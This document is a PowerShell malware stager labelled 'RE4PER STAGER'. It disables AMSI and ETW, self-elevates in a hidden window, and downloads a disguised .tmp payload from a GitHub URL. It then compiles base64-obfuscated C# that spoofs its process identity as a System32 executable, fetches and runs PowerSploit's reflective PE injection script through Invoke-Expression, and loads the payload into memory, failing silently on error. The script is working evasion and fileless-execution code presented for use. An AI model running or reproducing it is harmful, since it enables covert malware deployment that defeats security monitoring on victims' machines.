# ============================================================
# RE4PER STAGER — AMSI Patched, Fileless C++ Loader
# ============================================================

# 1. AMSI & ETW BYPASS (Blind the bouncer)
$a = [Ref].Assembly.GetTypes()
foreach($b in $a) {
    if ($b.Name -like "*iUtils") {
        $c = $b.GetFields('NonPublic,Static')
        foreach($d in $c) {
            if ($d.Name -like "*Context") {
                $d.SetValue($null, 0)
            }
        }
    }
}
# Patch ETW so logs don't show up
$e = [Ref].Assembly.GetTypes()
foreach($f in $e) {
    if ($f.Name -like "*EventProvider") {
        $g = $f.GetFields('NonPublic,Static')
        foreach($h in $g) {
            if ($h.Name -like "*m_enabled*") { $h.SetValue($null, $false) }
            if ($h.Name -like "*m_level*") { $h.SetValue($null, 0) }
        }
    }
}

# 2. CONFIG
$PayloadUrl   = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$RealName     = "UltraViewer_Service.exe" 
$TempDir      = $env:TEMP
$StagePath    = Join-Path $TempDir "~WRL087ds.tmp"

# 3. HELPERS
function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Stop-Conflicts {
    param([string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return }
    $base = $Name -replace '\.exe$', ''
    Get-Process -Name $base -ErrorAction SilentlyContinue | ForEach-Object {
        try { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue } catch {}
    }
    Start-Sleep -Milliseconds 600
}

# 4. MAIN
if (-not (Test-Admin)) {
    $self = $MyInvocation.MyCommand.Path
    if ($self) {
        Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$self`"" -Verb RunAs -WindowStyle Hidden
        [System.Environment]::Exit(0)
    }
}

Write-Host "Downloading payload..." -ForegroundColor Cyan
$wc = New-Object System.Net.WebClient
$wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
try { $wc.DownloadFile($PayloadUrl, $StagePath) } catch { Write-Host "Download failed." -ForegroundColor Red; [System.Environment]::Exit(1) } finally { $wc.Dispose() }

Write-Host "Reading payload into memory..." -ForegroundColor Cyan
$bytes = [System.IO.File]::ReadAllBytes($StagePath)

Write-Host "Deleting .tmp from disk..." -ForegroundColor Cyan
[System.IO.File]::Delete($StagePath)

Write-Host "Killing conflicts..." -ForegroundColor Cyan
Stop-Conflicts -Name $RealName

# 5. PEB SPOOF (Hidden inside a base64 string to evade static detection)
$b64Spoof = "dXNpbmcgU3lzdGVtOwp1c2luZyBTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXM7CnVzaW5nIFN5c3RlbS5UZXh0OwoKcHVibGljIGNsYXNzIFBlYlNwb29mIHsKICAgIFtEbGxJbXBvcnQoIm50ZGxsLmRsbCIpXQogICAgcHVibGljIHN0YXRpYyBleHRlcm4gaW50IE50UXVlcnlJbmZvcm1hdGlvblByb2Nlc3MoSW50UHRyIHByb2Nlc3NIYW5kbGUsIGludCBwcm9jZXNzSW5mb3JtYXRpb25DbGFzcywgcmVmIFBST0NFU1NfQkFTSUNfSU5GT1JNQVRJT04gcHJvY2Vzc0luZm9ybWF0aW9uLCBpbnQgcHJvY2Vzc0luZm9ybWF0aW9uTGVuZ3RoLCBvdXQgaW50IHJldHVybkxlbmd0aCk7CiAgICBbRGxsSW1wb3J0KCJrZXJuZWwzMi5kbGwiLCBTZXRMYXN0RXJyb3IgPSB0cnVlKV0KICAgIHB1YmxpYyBzdGF0aWMgZXh0ZXJuIGJvb2wgUmVhZFByb2Nlc3NNZW1vcnkoSW50UHRyIGhQcm9jZXNzLCBJbnRQdHIgbHBCYXNlQWRkcmVzcywgYnl0ZVtdIGxwQnVmZmVyLCBpbnQgZHdTaXplLCBvdXQgSW50UHRyIGxwTnVtYmVyT2ZCeXRlc1JlYWQpOwogICAgW0RsbEltcG9ydCgia2VybmVsMzIuZGxsIiwgU2V0TGFzdEVycm9yID0gdHJ1ZSldCiAgICBwdWJsaWMgc3RhdGljIGV4dGVybiBib29sIFdyaXRlUHJvY2Vzc01lbW9yeShJbnRQdHIgaFByb2Nlc3MsIEludFB0ciBscEJhc2VBZGRyZXNzLCBieXRlW10gbHBCdWZmZXIsIGludCBuU2l6ZSwgb3V0IEludFB0ciBscE51bWJlck9mQnl0ZXNXcml0dGVuKTsKCiAgICBbU3RydWN0TGF5b3V0KExheW91dEtpbmQuU2VxdWVudGlhbCldCiAgICBwdWJsaWMgc3RydWN0IFBST0NFU1NfQkFTSUNfSU5GT1JNQVRJT04gewogICAgICAgIHB1YmxpYyBJbnRQdHIgUmVzZXJ2ZWQxOyBwdWJsaWMgSW50UHRyIFBlYkJhc2VBZGRyZXNzOwogICAgICAgIHB1YmxpYyBJbnRQdHIgUmVzZXJ2ZWQyXzA7IHB1YmxpYyBJbnRQdHIgUmVzZXJ2ZWQyXzE7CiAgICAgICAgcHVibGljIEludFB0ciBVbmlxdWVQcm9jZXNzSWQ7IHB1YmxpYyBJbnRQdHIgUmVzZXJ2ZWQzOwogICAgfQoKICAgIHB1YmxpYyBzdGF0aWMgYm9vbCBTcG9vZihzdHJpbmcgc3Bvb2ZOYW1lKSB7CiAgICAgICAgSW50UHRyIGhQcm9jZXNzID0gU3lzdGVtLkRpYWdub3N0aWNzLlByb2Nlc3MuR2V0Q3VycmVudFByb2Nlc3MoKS5IYW5kbGU7CiAgICAgICAgUFJPQ0VTU19CQVNJQ19JTkZPUk1BVElPTiBwYmkgPSBuZXcgUFJPQ0VTU19CQVNJQ19JTkZPUk1BVElPTigpOwogICAgICAgIGludCByZXRMZW4gPSAwOwogICAgICAgIE50UXVlcnlJbmZvcm1hdGlvblByb2Nlc3MoaFByb2Nlc3MsIDAsIHJlZiBwYmksIE1hcnNoYWwuU2l6ZU9mKHBiZSksIG91dCByZXRMZW4pOwoKICAgICAgICBib29sIGlzNjQgPSBFbnZpcm9ubWVudC5JczY0Qml0UHJvY2VzczsKICAgICAgICBieXRlW10gcFBhcmFtc1B0ckJ5dGVzID0gbmV3IGJ5dGVbaXM2NCA/IDggOiA0XTsKICAgICAgICBJbnRQdHIgYnl0ZXNSZWFkOwogICAgICAgIFJlYWRQcm9jZXNzTWVtb3J5KGhQcm9jZXNzLCAoSW50UHRyKSgobG9uZylwYmkuUGViQmFzZUFkZHJlc3MgKyAoaXM2NCA/IDB4MjAgOiAweDEwKSksIHBQYXJhbXNQdHJCeXRlcywgcFBhcmFtc1B0ckJ5dGVzLkxlbmd0aCwgb3V0IGJ5dGVzUmVhZCk7CiAgICAgICAgbG9uZyBwUGFyYW1zID0gaXM2NCA/IEJpdENvbnZlcnRlci5Ub0ludDY0KHBQYXJhbXNQdHJCeXRlcywgMCkgOiBCaXRDb252ZXJ0ZXIuVG9JbnQzMihwUGFyYW1zUHRyQnl0ZXMsIDApOwoKICAgICAgICBieXRlW10gdXNCeXRlcyA9IG5ldyBieXRlWzE2XTsKICAgICAgICBSZWFkUHJvY2Vzc01lbW9yeShoUHJvY2VzcywgKEludFB0cikocFBhcmFtcyArIChpczY0ID8gMHg2MCA6IDB4MzgpKSwgdXNCeXRlcywgMTYsIG91dCBieXRlc1JlYWQpOwogICAgICAgIEludFB0ciBidWZQdHIgPSBpczY0ID8gKEludFB0cilCaXRDb252ZXJ0ZXIuVG9JbnQ2NCh1c0J5dGVzLCA4KSA6IChJbnRQdHIpQml0Q29udmVydGVyLlRvSW50MzIodXNCeXRlcywgNCk7CiAgICAgICAgdXNob3J0IG1heExlbiA9IEJpdENvbnZlcnRlci5Ub1VJbnQxNih1c0J5dGVzLCAyKTsKCiAgICAgICAgYnl0ZVtdIG5ld1BhdGhCeXRlcyA9IEVuY29kaW5nLlVuaWNvZGUuR2V0Qnl0ZXMoc3Bvb2ZOYW1lKTsKICAgICAgICBpZiAobmV3UGF0aEJ5dGVzLkxlbmd0aCA8PSBtYXhMZW4pIHsKICAgICAgICAgICAgV3JpdGVQcm9jZXNzTWVtb3J5KGhQcm9jZXNzLCBidWZQdHIsIG5ldyBieXRlW21heExlbl0sIG1heExlbiwgb3V0IGJ5dGVzUmVhZCk7CiAgICAgICAgICAgIFdyaXRlUHJvY2Vzc01lbW9yeShoUHJvY2VzcywgYnVmUHRyLCBuZXdQYXRoQnl0ZXMsIG5ld1BhdGhCeXRlcy5MZW5ndGgsIG91dCBieXRlc1JlYWQpOwogICAgICAgICAgICBieXRlW10gbmV3TGVuQnl0ZXMgPSBCaXRDb252ZXJ0ZXIuR2V0Qnl0ZXMoKHVzaG9ydCluZXdQYXRoQnl0ZXMuTGVuZ3RoKTsKICAgICAgICAgICAgV3JpdGVQcm9jZXNzTWVtb3J5KGhQcm9jZXNzLCAoSW50UHRyKShwUGFyYW1zICsgKGlzNjQgPyAweDYwIDogMHgzOCkpLCBuZXdMZW5CeXRlcywgMiwgb3V0IGJ5dGVzUmVhZCk7CiAgICAgICAgfQogICAgICAgIHJldHVybiB0cnVlOwogICAgfQp9"
$csharpCode = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($b64Spoof))
Add-Type -TypeDefinition $csharpCode -Language CSharp
[PebSpoof]::Spoof("C:\Windows\System32\$RealName")

# 6. DOWNLOAD & RUN INVOKE-REFLECTIVEPEINJECTION (Engine)
Write-Host "Executing Payload..." -ForegroundColor Green
$engineUrl = "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/CodeExecution/Invoke-ReflectivePEInjection.ps1"
$engineCode = (New-Object System.Net.WebClient).DownloadString($engineUrl)
# Using IEX on the engine, AMSI is already bypassed
Invoke-Expression $engineCode

# 7. INJECT C++ EXE INTO MEMORY
try {
    Invoke-ReflectivePEInjection -PEBytes $bytes -LocalProcess -ForceASLR
} catch {
    # Silent fail
}

# 8. EXIT
[System.Environment]::Exit(0)
